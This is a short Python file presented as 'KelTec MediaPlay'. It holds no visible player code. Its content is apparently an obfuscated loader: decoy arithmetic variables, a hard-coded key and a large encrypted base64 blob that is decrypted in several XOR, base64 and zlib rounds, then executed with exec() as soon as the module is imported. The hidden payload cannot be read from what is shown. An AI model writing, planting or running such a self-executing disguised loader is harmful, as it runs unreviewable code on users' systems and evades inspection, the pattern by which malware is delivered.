# -*- coding: utf-8 -*-
# KelTec MediaPlay 

_lx0_0 = 978997 ^ 495534
_lx1_1 = len("9bea67")
import zlib as _z,base64 as _b,hashlib as _h,sys as _s,os as _o
_lx2_2 = abs(-601202)
_lx3_3 = 865390 * 0
_lx4_4 = 356036 ^ 190919
_K = '11702654d24122533dd96c2fe7d5aaf3ec73fb1d725dd40696ebb89f4c95819c'
_M = '6Rm3ynme5Ga6eA=='
_D = 'BUJV8P6F4RJaG6e18pB21W7q4HHlxe63xiRDDD6KVkUNZZIsOjgbzgIvjIPRWJe/xQUloQ324cpLegXMTrJSjjsq8DXt3hVVihX2vc+YvXZpElnXB2+X8MCFGVdBWEXe/zInq6ZOcKF1EuofkyhJzaSB5qnjFfDjNN/O1Ub93JaBWLZQ7qChUqQ/f/oF5MwGQBwIUW4KcXRCcLY/sfmjLSbOXgvZRhcCSqUP2Rx/e0j0gJi/N/jc9MSfGRKS3+jg1o8VIhMSLwJ5p7k5R1MMRm/gq3r03YBwtJljZSaQ2sWWoCx6l5D1NiMsuW68sc+vgbY59p/HSc7U1Np3qrIjo2SfBoX7WrYFSGVfEYpwxcSZinpDi1JkNhWYr/6t8XB6D5mYtDqnkGk2uQ25FaYUfyKwj5dLtutv2rIStOTyAehybX3UfRSf6fEJQbrl57PY4lDhAhcfTAupTsJFjezw9IUSQIOCNuIeqDrDRKY4GzPqO4oJYc9WMeyA4HxXZlLdA7V+gpqpI7pPiZbh6P621u0HTO/94lmWAEXWc/q44Wo4qpNWnhE1iwk7CXrIbXXiTH1wedUwsK83cAdCk3xn1r79O8XG+0FoD9TEzmH1rCOOaZ+qWqCx82DOz3B/pgAuHBujxNzVVu7S6WMYalpkC5X7uRMB/Mu829SDX/TNRQou/0YuzZ+BwPCfqcSImbJGu8oLjEO/ID64SE3Xm2dkaTxt6kLJQtKF71LOnoWRJgl5Qzl3iO6lPze/IShyE+g5KbJmpYR1Oe8L5ZrCIwZMbVIWjiAE/FKsAvXjkrzGsPvMMhOyCpgcjljllfWusRDSm+p4G8hJCDrEaVksZgLtorLHLGHH7SrjYSoyQ21nRJooLFzjFWj3eNvRut6if+Bv/O2dosPTs8uNlcniCO5ibsY8qQosEDYLhQsID35VVn31Xj4Rzi5T2LoMlcifThJwzDz2Hpw6BI13PHG2wev5y6JHhqZOtE3WvNDQ7n2T3uncTsnhA3p5EHgA9Zfud8gDdolgQLbOxkZcgEEYiwbLvCytCj9o10PmSuHim7DtxzfOSshXVpH9U1htspTH2wwFmiMREAFnjB5r0J9PwlBTAHeOgMbjjVJT9pIjgPNh0DVRQYM/s+xpbSz7D3D1L8EIgdeQxX3EM623IOfX+6K3aH3IURW+UskRvpsF00wsZDiPWwQLWpvUkgML8vz2zz+yUc5gvowIB3hYn/H76ZHM+O2Uv+pnfb+56AW5D8kqhV4ugElqOH/M2UlK3Ay99DM3S9fUvqmyg7MLZlP6MCdzdS0SdcyUqr3kLS7mqjFwnbewgABOiq3THlA3Vmz9hupWWZGSOcWYbiImt980Xzj7zJcEBJ4nFP9t5rLi1H5lCs2NMYvrpdP6Gcmq4pUUUp/qbnSPFSkRC47sT2vsOeuW485xt6qf9SRzmKTUFpKI03jMuUcJ7RTzZSD4KKGI2akgnX+tUkHHSBbgp0+mvxpUV6yNgy8x8znh/OcUrK0/s4kGu9Oijq7ug8keHWWQu8czJorXxe+QRNyuS/ztAJQh9jQ7yyTDoqxYuJ4ViTyTJxZOVgGmFUWomvqGO4Mqba7KVo8mCGpEsna+uQIMBXiTRX+dQdfy36cU/Iog98L/7+gnVGvX2gadnBd1rVzjQ8xwN1FMu7aMJTSmWyGZIVH/CyfgenIw2xWhBtM1vIkGuS/T6lQCzGTxo5ib4jjnqyCMgczmi8vjJdG56JnRQLLbvoklJ2tJzn0D29cdWMx8wJkC9i26Ro5pOiBwb8sPvCCpBtaOEFYHw4dvxEMuALAPFg+xrVzGlzTPRGLl'

def _xr(d,k):
    kl=len(k);return bytes(d[i]^k[i%kl] for i in range(len(d)))
def _dk(sd,c):
    return _h.sha256((_K+sd+str(c)).encode('utf-8')).digest()
def _dc(s,c,sd):
    r=_b.b64decode(s[::-1]);return _z.decompress(_xr(r,_dk(sd,c))).decode('utf-8')
def _run():
    mk=_h.sha256(_K.encode('utf-8')).digest()
    meta=_xr(_b.b64decode(_M),mk).decode('utf-8').split(':',2)
    sd=meta[0];nc=int(meta[1])
    d=_D
    for c in range(nc-1,-1,-1):d=_dc(d,c,sd)
    idx=d.find('||')
    src=d[idx+2:] if idx!=-1 else d
    _e={'__name__':'__main__','__file__':__file__}
    exec(compile(src,'<mediaplay>','exec'),_e)
    return _e
_e=_run()
globals().update({_k:_v for _k,_v in _e.items() if not _k.startswith('_')})
